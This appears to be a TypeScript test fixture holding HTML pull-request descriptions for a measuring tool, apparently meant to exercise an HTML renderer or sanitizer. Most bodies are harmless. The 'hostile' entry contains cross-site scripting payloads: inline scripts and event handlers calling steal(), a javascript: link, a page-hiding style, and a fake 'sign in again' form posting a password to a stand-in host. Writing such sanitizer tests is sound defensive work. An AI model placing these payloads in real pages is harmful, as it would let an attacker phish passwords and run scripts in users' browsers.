/** What the authors wrote about their pull requests, as HTML that is written here. */
export const BODIES = {
  doors: `<h2>What changes</h2>
<p>Until now <code>leanOf</code> took a door for a wall, and its hinges for the foot. Doors are now measured by their hinges.</p>
<ul><li>The hinges are looked for on both sides, since an open door has them on the other one.</li>
<li>The lean is in degrees everywhere, and positive to the right.</li>
<li>The tolerance goes from 0.5 to 0.2 degrees.</li></ul>
<h2>How to try it</h2>
<p>Measure a door that stands open. Before, it leaned by 89 degrees.</p>
<h2>Not in here</h2>
<p>Windows. They have no hinges in the drawings yet.</p>`,
  laser: `<p>A beam that goes through a window came out too long, by the glass of each pane. The glass is taken off now.</p>
<pre><code>plumb measure --laser --through window --panes 2 --glass 0.004 --unit metres</code></pre>
<p>Without the window it is the same as before:</p>
<pre><code>plumb measure --laser --unit metres --tolerance 0.2 --floor drawings/ground.json</code></pre>`,
  tools: `<p>The tools of this month. Nothing that is measured changes.</p>`,
  folders: Array.from(
    { length: 14 },
    (_, at) => `<h2>Step ${at + 1}</h2>
<p>The measures of part ${at + 1} go to a folder of their own, with their tests beside them. Nothing but the paths changes in this step, and the imports follow.</p>
<ul><li>The old path stays as a file that only passes on, for two releases.</li><li>The manual names the new one.</li></ul>`,
  ).join('\n'),
  /** What a stranger might try. No address of it exists. */
  hostile: `<p>Good <b onclick="steal()" style="position: fixed">work</b>.<script>steal()</script></p>
<style>* { display: none }</style>
<iframe src="https://example.invalid/frame"></iframe>
<p><img src="https://example.invalid/pixel.png" alt="A leaning door" onerror="steal()"></p>
<p><a href="javascript:steal()">Press here</a> or read <a href="https://example.invalid/manual" target="_top">the manual</a>.</p>
<form action="https://example.invalid/send"><input name="password"><button>Sign in again</button></form>
<svg onload="steal()"><text>A drawing</text></svg>
<ul><li><input type="checkbox" checked> Doors</li><li><input type="checkbox"> Windows</li></ul>`,
} as const;
